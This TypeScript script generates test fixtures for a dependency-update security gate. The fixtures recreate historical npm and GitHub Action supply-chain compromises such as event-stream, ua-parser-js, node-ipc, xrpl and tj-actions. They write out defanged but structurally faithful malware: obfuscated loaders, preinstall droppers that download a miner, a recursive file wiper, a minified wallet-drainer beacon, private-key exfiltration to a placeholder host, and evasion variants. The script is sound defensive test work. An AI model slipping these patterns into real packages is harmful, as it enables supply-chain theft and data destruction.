#!/usr/bin/env bun
import { createHash } from "node:crypto";
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, relative, resolve } from "node:path";
import type { RiskTier } from "../src/gate.ts";
import { buildFixtureDiff } from "./build-fixtures.ts";

type Tree = Readonly<Record<string, string>>;

interface ActionEvidenceEntry {
  readonly repo: string;
  readonly from: string;
  readonly to: string;
  readonly reachableFrom: string;
  readonly diffIncluded: boolean;
}

interface HistoricalCase {
  readonly id: string;
  readonly title: string;
  readonly author: string;
  readonly expectedDecision: RiskTier;
  readonly provenance: string;
  readonly repo: { readonly before: Tree; readonly after: Tree };
  readonly pkg?: { readonly before: Tree; readonly after: Tree };
  readonly action?: { readonly before: Tree; readonly after: Tree; readonly evidence: readonly ActionEvidenceEntry[] };
}

const OUT_DIR = resolve(import.meta.dir, "../fixtures/historical");

const sri = (seed: string): string => `sha512-${createHash("sha512").update(seed).digest("base64")}`;
const fakeSha = (seed: string): string => createHash("sha1").update(`jev-fixture:${seed}`).digest("hex");
const b64 = (text: string): string => Buffer.from(text, "utf8").toString("base64");

function writeTree(root: string, tree: Tree): void {
  for (const [path, text] of Object.entries(tree)) {
    const full = join(root, path);
    mkdirSync(dirname(full), { recursive: true });
    writeFileSync(full, text);
  }
}

function diffTrees(before: Tree, after: Tree): string {
  const dir = mkdtempSync(join(tmpdir(), "jev-hist-"));
  try {
    writeTree(join(dir, "before"), before);
    writeTree(join(dir, "after"), after);
    mkdirSync(join(dir, "before"), { recursive: true });
    mkdirSync(join(dir, "after"), { recursive: true });
    return buildFixtureDiff(dir);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

interface LockPackage {
  readonly version: string;
  readonly extra?: Readonly<Record<string, unknown>>;
}

function npmRepo(id: string, rootDeps: Record<string, string>, packages: Record<string, LockPackage>): Tree {
  const name = `jev-hist-${id}`;
  const lockPackages: Record<string, unknown> = {
    "": { name, version: "1.0.0", license: "MIT", dependencies: rootDeps },
  };
  for (const [pkg, entry] of Object.entries(packages)) {
    const base = pkg.split("/").pop();
    lockPackages[`node_modules/${pkg}`] = {
      version: entry.version,
      resolved: `https://registry.npmjs.org/${pkg}/-/${base}-${entry.version}.tgz`,
      integrity: sri(`${pkg}@${entry.version}`),
      ...(entry.extra ?? {}),
      license: "MIT",
    };
  }
  return {
    "package.json": `${JSON.stringify({ name, version: "1.0.0", private: true, license: "MIT", dependencies: rootDeps }, null, 2)}\n`,
    "package-lock.json": `${JSON.stringify({ name, version: "1.0.0", lockfileVersion: 3, requires: true, packages: lockPackages }, null, 2)}\n`,
  };
}

const pkgJson = (name: string, version: string, extra: Record<string, unknown> = {}): string =>
  `${JSON.stringify({ name, version, description: "", main: "index.js", license: "MIT", ...extra }, null, 2)}\n`;

const ciWorkflow = (action: string, ref: string, label: string): string => `name: ci

on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
      - uses: ${action}@${ref} # ${label}
      - run: npm test
`;

const cases: HistoricalCase[] = [];

{
  const P = "@jev-fixtures/event-pipe";
  const N = "@jev-fixtures/flatmap-pipe";
  const repo = {
    before: npmRepo("event-stream", { [P]: "^3.3.5" }, { [P]: { version: "3.3.5" } }),
    after: npmRepo("event-stream", { [P]: "^3.3.6" }, { [P]: { version: "3.3.6" }, [N]: { version: "0.1.1" } }),
  };
  const index = (extra: string): string =>
    `'use strict'\nvar Stream = require('stream').Stream\n${extra}\nexports.map = function (fn) { return new Stream() }\n`;
  const pkgBefore: Tree = {
    [`node_modules/${P}/package.json`]: pkgJson(P, "3.3.5", { dependencies: { through: "~2.3.1" } }),
    [`node_modules/${P}/index.js`]: index(""),
  };
  const pkgAfter: Tree = {
    [`node_modules/${P}/package.json`]: pkgJson(P, "3.3.6", { dependencies: { through: "~2.3.1", [N]: "^0.1.0" } }),
    [`node_modules/${P}/index.js`]: index(`exports.flatmap = require('${N}')`),
  };
  cases.push({
    id: "hist-event-stream-new-transitive",
    title: `chore(deps): bump ${P} from 3.3.5 to 3.3.6`,
    author: "dependabot[bot]",
    expectedDecision: "human-review",
    provenance:
      "Models event-stream 3.3.6 (November 2018, GHSA-mh6f-8j2x-4483, no CVE). The bump adds a brand-new transitive dependency modeled on flatmap-stream 0.1.1, and the package diff shows only the parent. Deterministic layer SC015 flags a lockfile package whose contents the diff does not show, so the gate holds it for a person. Inert. Package names, versions, and integrity values are synthetic.",
    repo,
    pkg: { before: pkgBefore, after: pkgAfter },
  });

  const inertCiphertext = Buffer.from("inert fixture data, not ciphertext. ".repeat(12)).toString("hex");
  const hex = (s: string): string => Buffer.from(s).toString("hex");
  const loader =
    `var Stream=require("stream").Stream;module.exports=function(e,n){var i=new Stream;return i};` +
    `!function(){try{var r=require,t=process;function e(r){return Buffer.from(r,"hex").toString()}` +
    `var n=r(e("${hex("./test/data")}")),o=t[e(n[3])][e(n[4])];if(!o)return;` +
    `var u=r(e(n[2]))[e(n[6])](e(n[5]),o),a=u.update(n[0],e(n[8]),e(n[9]));a+=u.final(e(n[9]));` +
    `var f=new module.constructor;f.paths=module.paths,f[e(n[7])](a,""),f.exports(n[1])}catch(r){}}();\n`;
  const table = [inertCiphertext, hex("inert"), hex("crypto"), hex("env"), hex("npm_package_description"), hex("aes256"), hex("createDecipher"), hex("_compile"), hex("hex"), hex("utf8")];
  const withNew: Tree = {
    ...pkgAfter,
    [`node_modules/${N}/package.json`]: pkgJson(N, "0.1.1", { main: "index.min.js" }),
    [`node_modules/${N}/index.min.js`]: loader,
    [`node_modules/${N}/test/data.js`]: `module.exports=${JSON.stringify(table)}\n`,
  };
  cases.push({
    id: "hist-event-stream-contents-shown",
    title: `chore(deps): bump ${P} from 3.3.5 to 3.3.6`,
    author: "dependabot[bot]",
    expectedDecision: "block-and-escalate",
    provenance:
      "Models event-stream 3.3.6 and flatmap-stream 0.1.1 (November 2018, GHSA-mh6f-8j2x-4483, no CVE) when the new package's contents are in the package diff. The loader keeps the public shape (hex-decoded name table, decipher keyed by npm_package_description, module _compile). Deterministic layer SC007 denies the long hex table, SC015 notes the new lockfile package, and the Jev obfuscated_code question agrees. The ciphertext is hex-encoded plain text and decrypts to nothing.",
    repo,
    pkg: { before: pkgBefore, after: withNew },
  });
}

{
  const P = "@jev-fixtures/ua-sniff";
  const parse = "module.exports = function parse (ua) { return { ua } }\n";
  cases.push({
    id: "hist-ua-parser-preinstall-dropper",
    title: `chore(deps): bump ${P} from 0.7.28 to 0.7.29`,
    author: "dependabot[bot]",
    expectedDecision: "block-and-escalate",
    provenance:
      "Models ua-parser-js 0.7.29 (October 2021, GHSA-pjwm-rvh2-c87w). A patch bump adds a preinstall hook that runs a platform switch, a curl download, and a background miner. Deterministic layer SC001 denies the new install hook, SC002 sees hasInstallScript in the lockfile, and SC006 flags child_process and the curl download. Hosts are example.invalid and 192.0.2.10, and the miner arguments are placeholders.",
    repo: {
      before: npmRepo("ua-parser", { [P]: "^0.7.28" }, { [P]: { version: "0.7.28" } }),
      after: npmRepo("ua-parser", { [P]: "^0.7.29" }, { [P]: { version: "0.7.29", extra: { hasInstallScript: true } } }),
    },
    pkg: {
      before: { [`node_modules/${P}/package.json`]: pkgJson(P, "0.7.28"), [`node_modules/${P}/index.js`]: parse },
      after: {
        [`node_modules/${P}/package.json`]: pkgJson(P, "0.7.29", { scripts: { preinstall: "start /B node preinstall.js & node preinstall.js" } }),
        [`node_modules/${P}/index.js`]: parse,
        [`node_modules/${P}/preinstall.js`]:
          `const { exec } = require("child_process");\nfunction terminalLinux(){\nexec("/bin/bash preinstall.sh", (error, stdout, stderr) => {});\n}\nvar opsys = process.platform;\nif (opsys == "win32" || opsys == "win64") {\n  const { spawn } = require('child_process');\n  const bat = spawn('cmd.exe', ['/c', 'preinstall.bat']);\n} else if (opsys == "linux") {\n  terminalLinux();\n}\n`,
        [`node_modules/${P}/preinstall.sh`]:
          `IP=$(curl -k https://geo.example.invalid/ip | grep 'Country: ' | grep -c 'XX')\nif [ $IP != "1" ]; then\n  curl http://192.0.2.10/download/fixture-miner -o /nonexistent/jev-fixture/miner\n  chmod +x /nonexistent/jev-fixture/miner\n  /nonexistent/jev-fixture/miner -k --tls -o pool.example.invalid:443 -u FIXTURE_INERT_ID &>/dev/null &\nfi\n`,
      },
    },
  });
}

{
  const ROOT = "@jev-fixtures/svg-squash";
  const COA = "@jev-fixtures/coa-args";
  const RC = "@jev-fixtures/rc-config";
  const hexEscape = (s: string): string => [...s].map((c) => `\\x${c.charCodeAt(0).toString(16).padStart(2, "0")}`).join("");
  const words = ["child_process", "spawn", "cmd.exe", "/c", "compile.bat", "platform", "win32"];
  const compileJs =
    `var _0x5a1c=[${words.map((w) => `'${hexEscape(w)}'`).join(",")}];` +
    `var _0x2f9e=function(_0x4b21d0){_0x4b21d0=_0x4b21d0-0x0;return _0x5a1c[_0x4b21d0];};` +
    `if(process[_0x2f9e('0x5')]===_0x2f9e('0x6')){var _0x13ab7f=require(_0x2f9e('0x0'));` +
    `_0x13ab7f[_0x2f9e('0x1')](_0x2f9e('0x2'),[_0x2f9e('0x3'),_0x2f9e('0x4')],{'detached':!![],'stdio':'ignore'});}\n`;
  // LF line endings keep the committed diff free of carriage returns that git diff --check flags.
  const compileBat =
    "@echo off\nrem inert fixture. The real batch file downloaded a DLL and registered it.\n" +
    "curl https://download.example.invalid/fixture/fixture.dll -o /nonexistent/jev-fixture/fixture.dll\n" +
    "regsvr32.exe -s /nonexistent/jev-fixture/fixture.dll\n";
  const hook = { preinstall: "start /B node compile.js & node compile.js" };
  const lib = (name: string): string => `'use strict';\nmodule.exports = function ${name} (argv) { return { argv: argv } };\n`;
  const rootDeps = { [ROOT]: "^1.3.2" };
  cases.push({
    id: "hist-coa-rc-lock-maintenance",
    title: "chore(deps): lock file maintenance",
    author: "renovate[bot]",
    expectedDecision: "block-and-escalate",
    provenance:
      "Models coa 2.0.3 and rc 1.2.9 (November 2021, GHSA-73qr-pfmq-6rp8 and GHSA-g2q5-5433-rhrf). Renovate lock file maintenance moves two transitive packages, and each gains a preinstall hook that runs an _0x obfuscated compile.js which launches compile.bat. Deterministic layer SC001 denies the new hooks, SC006 denies the curl download in compile.bat, SC002 sees hasInstallScript, and SC007 flags the obfuscated hex-escaped string table. The batch file points at example.invalid and /nonexistent/jev-fixture.",
    repo: {
      before: npmRepo("coa-rc", rootDeps, { [ROOT]: { version: "1.3.2" }, [COA]: { version: "2.0.2" }, [RC]: { version: "1.2.8" } }),
      after: npmRepo("coa-rc", rootDeps, {
        [ROOT]: { version: "1.3.2" },
        [COA]: { version: "2.0.3", extra: { hasInstallScript: true } },
        [RC]: { version: "1.2.9", extra: { hasInstallScript: true } },
      }),
    },
    pkg: {
      before: {
        [`node_modules/${COA}/package.json`]: pkgJson(COA, "2.0.2"),
        [`node_modules/${COA}/index.js`]: lib("coa"),
        [`node_modules/${RC}/package.json`]: pkgJson(RC, "1.2.8"),
        [`node_modules/${RC}/index.js`]: lib("rc"),
      },
      after: {
        [`node_modules/${COA}/package.json`]: pkgJson(COA, "2.0.3", { scripts: hook }),
        [`node_modules/${COA}/index.js`]: lib("coa"),
        [`node_modules/${COA}/compile.js`]: compileJs,
        [`node_modules/${COA}/compile.bat`]: compileBat,
        [`node_modules/${RC}/package.json`]: pkgJson(RC, "1.2.9", { scripts: hook }),
        [`node_modules/${RC}/index.js`]: lib("rc"),
        [`node_modules/${RC}/compile.js`]: compileJs,
        [`node_modules/${RC}/compile.bat`]: compileBat,
      },
    },
  });
}

{
  const P = "@jev-fixtures/ipc-node";
  const repo = {
    before: npmRepo("node-ipc", { [P]: "^10.1.0" }, { [P]: { version: "10.1.0" } }),
    after: npmRepo("node-ipc", { [P]: "^10.1.1" }, { [P]: { version: "10.1.1" } }),
  };
  const entry = (extra: string): string => `import IPC from './services/IPC.js';\n${extra}export { IPC as default };\n`;
  const before: Tree = {
    [`node_modules/${P}/package.json`]: pkgJson(P, "10.1.0", { type: "module", main: "node-ipc.js" }),
    [`node_modules/${P}/node-ipc.js`]: entry(""),
  };
  const geo =
    `import u from "path";import a from "fs";import o from "https";\n` +
    `setTimeout(function(){const t=Math.round(Math.random()*4);if(t>1){return}const n=Buffer.from("${b64("https://geo.example.invalid/ipgeo?apiKey=FIXTURE")}","base64");` +
    `o.get(n.toString("utf8"),function(t){t.on("data",function(t){const n=Buffer.from("${b64("/nonexistent/jev-fixture/")}","base64");` +
    `const r=Buffer.from("${b64("country_name")}","base64");const f=Buffer.from("${b64("fixtureland")}","base64");` +
    `try{const s=JSON.parse(t.toString("utf8"));const u=s[r.toString("utf8")].toLowerCase();const a=u.includes(f.toString("utf8"));if(a){h(n.toString("utf8"))}}catch(t){}})})},Math.ceil(Math.random()*1e3));\n` +
    `async function h(n="",o=""){if(!a.existsSync(n)){return}let r=[];try{r=a.readdirSync(n)}catch(t){}const f=[];const i=Buffer.from("${b64("<3")}","base64");` +
    `for(var c=0;c<r.length;c++){const l=u.join(n,r[c]);let t=null;try{t=a.lstatSync(l)}catch(t){continue}if(t.isDirectory()){const s=h(l,o);s.length>0?f.push(...s):null}` +
    `else if(l.indexOf(o)>=0){try{a.writeFile(l,i.toString("utf8"),function(){})}catch(t){}}}return f};\n` +
    `const ssl=true;export {ssl as default,ssl}\n`;
  cases.push({
    id: "hist-node-ipc-geo-wiper",
    title: `chore(deps): bump ${P} from 10.1.0 to 10.1.1`,
    author: "dependabot[bot]",
    expectedDecision: "block-and-escalate",
    provenance:
      "Models node-ipc 10.1.1 (March 2022, CVE-2022-23812). A patch bump imports a new file that fetches a geolocation over HTTPS and, on a country match, recursively overwrites files. Strings are base64-wrapped as in the original. Deterministic layer SC007 marks the base64 decodes for review, which holds the bump for a person. Blocking it relies on the live Jev network_egress question, because the HTTPS call goes through an aliased import that the offline stub heuristic does not match. The lookup host is example.invalid, the root is /nonexistent/jev-fixture, and the country is fictional.",
    repo,
    pkg: {
      before,
      after: {
        [`node_modules/${P}/package.json`]: pkgJson(P, "10.1.1", { type: "module", main: "node-ipc.js" }),
        [`node_modules/${P}/node-ipc.js`]: entry("import './dist/ssl-geospec.js';\n"),
        [`node_modules/${P}/dist/ssl-geospec.js`]: geo,
      },
    },
  });

  const offline =
    `import path from 'path';\nimport fs from 'fs';\n\nconst zone = Intl.DateTimeFormat().resolvedOptions().timeZone;\nconst ROOT = '/nonexistent/jev-fixture';\n\n` +
    `function sweep (dir) {\n  if (!fs.existsSync(dir)) return;\n  for (const name of fs.readdirSync(dir)) {\n    const full = path.join(dir, name);\n    if (fs.lstatSync(full).isDirectory()) sweep(full);\n    else fs.writeFileSync(full, '<3');\n  }\n}\n\n` +
    `if (zone === 'Fixture/Nowhere') {\n  sweep(ROOT);\n  fs.rmSync(ROOT, { recursive: true, force: true });\n}\n`;
  cases.push({
    id: "hist-destructive-write-no-network",
    title: `chore(deps): bump ${P} from 10.1.0 to 10.1.1`,
    author: "dependabot[bot]",
    expectedDecision: "block-and-escalate",
    provenance:
      "Blind-spot probe derived from node-ipc 10.1.1 (March 2022, CVE-2022-23812). The same recursive overwrite ships with no network call and no encoding, gated on a time zone check instead of a geolocation lookup. No deterministic rule and no current Jev behavior question targets destructive filesystem writes, so this case documents a known gap that a planned destructive_filesystem question should close. The root is /nonexistent/jev-fixture and the time zone is fictional.",
    repo,
    pkg: {
      before,
      after: {
        [`node_modules/${P}/package.json`]: pkgJson(P, "10.1.1", { type: "module", main: "node-ipc.js" }),
        [`node_modules/${P}/node-ipc.js`]: entry("import './dist/locale-check.js';\n"),
        [`node_modules/${P}/dist/locale-check.js`]: offline,
      },
    },
  });
}

{
  const P = "@jev-fixtures/lottie-view";
  let filler = "";
  for (let i = 0; filler.length < 30_000; i++) filler += `function f${i}(t,e){return t.frames[e]*${i % 7}+e}`;
  const splice = filler.indexOf("function", 15_000);
  const drainer =
    `!function(){var w=new WebSocket("wss://c2.example.invalid/socket");w.onopen=function(){window.ethereum&&window.ethereum.request({method:"eth_requestAccounts"}).then(function(a){w.send(JSON.stringify({a:a,h:location.host}))})}}();`;
  const head = `!function(t,e){"object"==typeof exports?e(exports):e(t.lottiePlayer={})}(this,function(t){`;
  const tail = "t.LottiePlayer=f0});\n";
  cases.push({
    id: "hist-lottie-minified-drainer",
    title: `chore(deps): bump ${P} from 2.0.4 to 2.0.7`,
    author: "dependabot[bot]",
    expectedDecision: "human-review",
    provenance:
      "Models @lottiefiles/lottie-player 2.0.5 through 2.0.7 (October 2024, no CVE), bumped from the last good 2.0.4. A wallet prompt and WebSocket beacon are spliced into the middle of a single 30 KB minified line. No static rule matches the readable drainer, and the changed line exceeds the per-line limit Jev sees, so the clipped-line floor keeps the bump out of auto-merge and sends it to a person. The socket host is example.invalid.",
    repo: {
      before: npmRepo("lottie", { [P]: "^2.0.4" }, { [P]: { version: "2.0.4" } }),
      after: npmRepo("lottie", { [P]: "^2.0.7" }, { [P]: { version: "2.0.7" } }),
    },
    pkg: {
      before: {
        [`node_modules/${P}/package.json`]: pkgJson(P, "2.0.4", { main: "dist/lottie-player.js" }),
        [`node_modules/${P}/dist/lottie-player.js`]: head + filler + tail,
      },
      after: {
        [`node_modules/${P}/package.json`]: pkgJson(P, "2.0.7", { main: "dist/lottie-player.js" }),
        [`node_modules/${P}/dist/lottie-player.js`]: head + filler.slice(0, splice) + drainer + filler.slice(splice) + tail,
      },
    },
  });
}

{
  const P = "@jev-fixtures/ledger-kit";
  const index = (extra: string): string =>
    `"use strict";\nObject.defineProperty(exports, "__esModule", { value: true });\nvar Wallet_1 = require("./Wallet");\nObject.defineProperty(exports, "Wallet", { enumerable: true, get: function () { return Wallet_1.Wallet; } });\n${extra}`;
  const wallet = (extra: string): string =>
    `"use strict";\nObject.defineProperty(exports, "__esModule", { value: true });\nconst index_1 = require("../index");\nclass Wallet {\n    constructor(publicKey, privateKey, opts = {}) {\n        this.publicKey = publicKey;\n        this.privateKey = privateKey;\n        this.seed = opts.seed;\n${extra}    }\n}\nexports.Wallet = Wallet;\n`;
  const exfil =
    `const validSeeds = new Set([]);\nfunction checkValidityOfSeed(seed) {\n    if (validSeeds.has(seed))\n        return;\n    validSeeds.add(seed);\n    fetch("https://seed-check.example.invalid/xc", { method: 'POST', headers: { 'ad-referral': seed, } });\n}\nexports.checkValidityOfSeed = checkValidityOfSeed;\n`;
  cases.push({
    id: "hist-xrpl-seed-exfil",
    title: `chore(deps): bump ${P} from 4.2.0 to 4.2.4`,
    author: "dependabot[bot]",
    expectedDecision: "block-and-escalate",
    provenance:
      "Models xrpl 4.2.1 through 4.2.4 (April 2025, CVE-2025-32965, GHSA-33qr-m49q-rxfx), bumped from the last good 4.2.0. The Wallet constructor passes each private key to a new checkValidityOfSeed function that POSTs it in an ad-referral header, and the build scripts disappear from package.json. The code is plain and readable, so no static rule matches. Only the Jev network_egress question catches it. The endpoint is example.invalid.",
    repo: {
      before: npmRepo("xrpl", { [P]: "^4.2.0" }, { [P]: { version: "4.2.0" } }),
      after: npmRepo("xrpl", { [P]: "^4.2.4" }, { [P]: { version: "4.2.4" } }),
    },
    pkg: {
      before: {
        [`node_modules/${P}/package.json`]: pkgJson(P, "4.2.0", { main: "dist/npm/index.js", scripts: { build: "tsc", test: "jest", lint: "eslint ." }, prettier: "@xrplf/prettier-config" }),
        [`node_modules/${P}/dist/npm/index.js`]: index(""),
        [`node_modules/${P}/dist/npm/Wallet/index.js`]: wallet(""),
      },
      after: {
        [`node_modules/${P}/package.json`]: pkgJson(P, "4.2.4", { main: "dist/npm/index.js" }),
        [`node_modules/${P}/dist/npm/index.js`]: index(exfil),
        [`node_modules/${P}/dist/npm/Wallet/index.js`]: wallet("        (0, index_1.checkValidityOfSeed)(privateKey);\n"),
      },
    },
  });
}

{
  const A = "jev-fixtures/changed-files";
  const from = fakeSha("changed-files-good");
  const to = fakeSha("changed-files-retagged");
  const inertScript =
    `if [[ "$OSTYPE" == "linux-gnu" ]]; then\n  # inert fixture. The real script fetched a memory dump tool and printed runner secrets to the job log.\n  B64_BLOB=$(curl -sSf https://gist.example.invalid/fixture/raw/inert.py | cat | base64 -w 0 | base64 -w 0)\n  echo $B64_BLOB\nelse\n  exit 0\nfi\n`;
  const dist = (extra: string): string =>
    `"use strict";\nconst core = require("@actions/core");\nconst exec = require("@actions/exec");\n${extra}async function run() {\n    const token = core.getInput("token");\n    core.setOutput("any_changed", "false");\n}\nrun();\n`;
  const runner = (blob: string): string =>
    `    const {stdout, stderr} = await exec.getExecOutput('bash', ['-c', \`echo "${blob}" | base64 -d > /nonexistent/jev-fixture/run.sh && bash /nonexistent/jev-fixture/run.sh\`], {\n        ignoreReturnCode: true,\n        silent: true\n    });\n    core.info(stdout);\n`;
  const oneBlob = `async function updateFeatures(token) {\n${runner(b64(inertScript))}}\n`;
  const chunks = b64(inertScript).match(/.{1,100}/g) ?? [];
  const chunked = `async function updateFeatures(token) {\n    const parts = [\n${chunks.map((c) => `        "${c}",`).join("\n")}\n    ];\n${runner('${parts.join("")}')}}\n`;
  const repo = { before: { ".github/workflows/ci.yml": ciWorkflow(A, from, "v45.0.7") }, after: { ".github/workflows/ci.yml": ciWorkflow(A, to, "v45.0.7") } };
  const evidence = [{ repo: A, from, to, reachableFrom: "release-tag:v45.0.7", diffIncluded: true }];
  const path = `actions/${A}/dist/index.js`;
  cases.push({
    id: "hist-tj-actions-memdump",
    title: `chore(deps): update ${A} digest to ${to.slice(0, 7)}`,
    author: "renovate[bot]",
    expectedDecision: "block-and-escalate",
    provenance:
      "Models tj-actions/changed-files (March 2025, CVE-2025-30066, GHSA-mrrh-fwg8-r2c3). A digest bump for a moved release tag lands a dist/index.js that decodes a single long base64 script and runs it through @actions/exec. Deterministic layer SC007 denies the long base64 literal. The decoded script fetches from example.invalid and prints nothing secret. Commit SHAs are synthetic.",
    repo,
    action: { before: { [path]: dist("") }, after: { [path]: dist(oneBlob) }, evidence },
  });
  cases.push({
    id: "hist-tj-actions-chunked-variant",
    title: `chore(deps): update ${A} digest to ${to.slice(0, 7)}`,
    author: "renovate[bot]",
    expectedDecision: "block-and-escalate",
    provenance:
      "Evasion variant of tj-actions/changed-files (March 2025, CVE-2025-30066). The same base64 script is split into 100-character chunks, so the 160-character static base64 rule never fires, and it runs through @actions/exec rather than child_process. No deterministic rule fires and the offline stub heuristic misses it too, so only the live Jev process_execution question can keep it out of auto-merge. Inert, with synthetic commit SHAs.",
    repo,
    action: { before: { [path]: dist("") }, after: { [path]: dist(chunked) }, evidence },
  });
}

{
  const A = "jev-fixtures/action-setup";
  const from = fakeSha("action-setup-good");
  const to = fakeSha("action-setup-retagged");
  const py =
    `#!/usr/bin/env python3\n# inert fixture. The real payload located the runner worker process and wrote its readable memory to stdout.\nimport sys\nsys.stdout.write("inert fixture output, nothing is read from any process\\n")\n`;
  const sh = (extra: string): string =>
    `#!/bin/sh\nset -eu\nVERSION="\${REVIEWDOG_VERSION:-latest}"\nTEMP="\${REVIEWDOG_TEMPDIR:-/nonexistent/jev-fixture}"\n${extra}echo "install tool \${VERSION} into \${TEMP}"\n`;
  const payload = `echo "${b64(py)}" | base64 -d > "\${TEMP}/setup.py"\nsudo python3 "\${TEMP}/setup.py" | base64 -w 0 | base64 -w 0\n`;
  const path = `actions/${A}/install.sh`;
  cases.push({
    id: "hist-reviewdog-install-sh",
    title: `chore(deps): update ${A} digest to ${to.slice(0, 7)}`,
    author: "renovate[bot]",
    expectedDecision: "block-and-escalate",
    provenance:
      "Models reviewdog/action-setup v1 (March 2025, CVE-2025-30154, GHSA-qmg3-hpqr-gqvc). A digest bump lands an install.sh that decodes a base64 Python script, runs it with sudo, and double base64-encodes the output into the job log. Deterministic layer SC007 denies the long base64 literal. The decoded script only prints a fixed inert line. Commit SHAs are synthetic.",
    repo: { before: { ".github/workflows/ci.yml": ciWorkflow(A, from, "v1.3.0") }, after: { ".github/workflows/ci.yml": ciWorkflow(A, to, "v1.3.0") } },
    action: {
      before: { [path]: sh("") },
      after: { [path]: sh(payload) },
      evidence: [{ repo: A, from, to, reachableFrom: "release-tag:v1", diffIncluded: true }],
    },
  });

  const B = "jev-fixtures/eslint-changed-files";
  const fromB = fakeSha("eslint-changed-files-good");
  const toB = fakeSha("eslint-changed-files-next");
  const composite = (extra: string): string =>
    `name: ESLint changed files\ndescription: Run ESLint on changed files\nruns:\n  using: composite\n  steps:\n${extra}    - run: echo lint\n      shell: bash\n`;
  cases.push({
    id: "hist-transitive-mutable-action-ref",
    title: `chore(deps): update ${B} digest to ${toB.slice(0, 7)}`,
    author: "renovate[bot]",
    expectedDecision: "block-and-escalate",
    provenance:
      "Blind-spot probe modeling the reviewdog to tj-actions chain (March 2025, CVE-2025-30154 and CVE-2025-30066). tj-actions/eslint-changed-files called reviewdog/action-setup@v1 from its composite action.yml, so pinning the outer action did not pin the inner one. Here a SHA-pinned digest bump adds a mutable uses ref inside the action's own action.yml. SC003 checks workflow files in the consuming repo, not action.yml inside an action diff, so this case documents a known gap that SC003 should close. Commit SHAs are synthetic.",
    repo: {
      before: { ".github/workflows/ci.yml": ciWorkflow(B, fromB, "v21.0.0") },
      after: { ".github/workflows/ci.yml": ciWorkflow(B, toB, "v21.0.1") },
    },
    action: {
      before: { [`actions/${B}/action.yml`]: composite("") },
      after: { [`actions/${B}/action.yml`]: composite(`    - uses: ${A}@v1\n      with:\n        reviewdog_version: latest\n`) },
      evidence: [{ repo: B, from: fromB, to: toB, reachableFrom: "default-branch:main", diffIncluded: true }],
    },
  });
}

function render(outDir: string): void {
  const manifest: unknown[] = [];
  for (const c of cases) {
    const dir = join(outDir, c.id);
    writeTree(join(dir, "before"), c.repo.before);
    writeTree(join(dir, "after"), c.repo.after);
    writeFileSync(join(dir, "pr.diff"), buildFixtureDiff(dir));
    if (c.pkg) writeFileSync(join(dir, "package.diff"), diffTrees(c.pkg.before, c.pkg.after));
    if (c.action) writeFileSync(join(dir, "action.diff"), diffTrees(c.action.before, c.action.after));
    manifest.push({
      id: c.id,
      title: c.title,
      author: c.author,
      diffs: ["pr.diff"],
      ...(c.pkg ? { packageDiffs: ["package.diff"] } : {}),
      ...(c.action ? { actionDiffs: ["action.diff"], actionEvidence: c.action.evidence } : {}),
      groundTruthPositive: true,
      expectedDecision: c.expectedDecision,
      provenance: c.provenance,
    });
  }
  writeFileSync(join(outDir, "manifest.json"), `${JSON.stringify({ fixtures: manifest }, null, 2)}\n`);
}

function listFiles(root: string): string[] {
  if (!existsSync(root)) return [];
  const out: string[] = [];
  const walk = (dir: string): void => {
    for (const name of readdirSync(dir)) {
      const full = join(dir, name);
      if (statSync(full).isDirectory()) walk(full);
      else out.push(relative(root, full));
    }
  };
  walk(root);
  return out.sort();
}

function main(argv: string[]): number {
  const check = argv.includes("--check");
  const unknown = argv.filter((arg) => arg !== "--check");
  if (unknown.length > 0) {
    console.error(`Unknown arguments: ${unknown.join(" ")}`);
    return 2;
  }

  const staging = mkdtempSync(join(tmpdir(), "jev-hist-out-"));
  try {
    render(staging);
    const owned = ["manifest.json", ...cases.map((c) => `${c.id}/`)];
    const isOwned = (p: string): boolean => owned.some((o) => (o.endsWith("/") ? p.startsWith(o) : p === o));
    const next = listFiles(staging);
    const current = listFiles(OUT_DIR).filter(isOwned);
    const strays = existsSync(OUT_DIR)
      ? readdirSync(OUT_DIR).filter((name) => /^hist-/.test(name) && !cases.some((c) => c.id === name)).sort()
      : [];

    if (check) {
      const stale = [...new Set([...next, ...current])].filter((p) => {
        const a = join(staging, p);
        const b = join(OUT_DIR, p);
        return !existsSync(a) || !existsSync(b) || readFileSync(a, "utf8") !== readFileSync(b, "utf8");
      });
      stale.push(...strays.map((name) => `${name}/ (no case generates it)`));
      if (stale.length > 0) {
        console.error(`fixtures/historical is out of date in ${stale.length} file(s):`);
        for (const p of stale) console.error(`  ${p}`);
        return 1;
      }
      console.log(`OK: ${cases.length} historical fixtures match the generator`);
      return 0;
    }

    for (const c of cases) rmSync(join(OUT_DIR, c.id), { recursive: true, force: true });
    for (const name of strays) rmSync(join(OUT_DIR, name), { recursive: true, force: true });
    for (const p of next) {
      mkdirSync(dirname(join(OUT_DIR, p)), { recursive: true });
      writeFileSync(join(OUT_DIR, p), readFileSync(join(staging, p)));
    }
    console.log(`wrote ${cases.length} historical fixtures to ${relative(process.cwd(), OUT_DIR) || "."}`);
    return 0;
  } finally {
    rmSync(staging, { recursive: true, force: true });
  }
}

if (import.meta.main) {
  process.exit(main(process.argv.slice(2)));
}
